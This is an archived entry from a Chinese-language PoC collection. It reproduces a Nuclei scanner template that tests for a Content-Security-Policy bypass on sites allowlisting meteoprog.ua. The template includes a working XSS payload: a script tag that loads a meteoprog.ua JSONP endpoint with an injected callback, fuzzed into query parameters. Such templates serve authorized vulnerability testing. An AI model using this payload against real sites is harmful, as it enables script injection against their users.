---
title: 'meteoprog-csp-bypass: Content-Security-Policy Bypass - Meteoprog'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Meteoprog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/meteoprog-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cSJWVPxMFHS5D_jUUMSnN9dSqT5aJBghUSLzBheXt4QuLthuAuBzhuzK-zqbgxg037GT4ezrmbiSB_VjDi0rYi604ylwAjBiVkxJR6nLNw
references:
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
- https://github.com/google/csp-evaluator/blob/master/allowlist_bypasses/json/jsonp.json
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/jsonp.ts
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/Intruders/jsonp_endpoint.txt
---

# meteoprog-csp-bypass: Content-Security-Policy Bypass - Meteoprog

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cSJWVPxMFHS5D_jUUMSnN9dSqT5aJBghUSLzBheXt4QuLthuAuBzhuzK-zqbgxg037GT4ezrmbiSB_VjDi0rYi604ylwAjBiVkxJR6nLNw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Meteoprog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: meteoprog-csp-bypass

info:
  name: Content-Security-Policy Bypass - Meteoprog
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,meteoprog,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "meteoprog.ua"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: meteoprog_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.meteoprog.ua/data/weather/informer/Poltava.js?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "meteoprog_csp_xss == true"
# digest: 490a0046304402206b21ec21c67f7261adcd29651e1af676bfcbf5868d4c63f5ca431fb2a24adc8b02201a3fa43d4831c06871f78117185d88e7d08d9efe5053209d7e98479a871ef8c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_meteoprog-csp-bypass-content-security-policy-bypass-meteoprog.yaml`](../../pocs/2025/2025_meteoprog-csp-bypass-content-security-policy-bypass-meteoprog.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/meteoprog-csp-bypass.yaml
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
- https://github.com/google/csp-evaluator/blob/master/allowlist_bypasses/json/jsonp.json
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/jsonp.ts
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/Intruders/jsonp_endpoint.txt
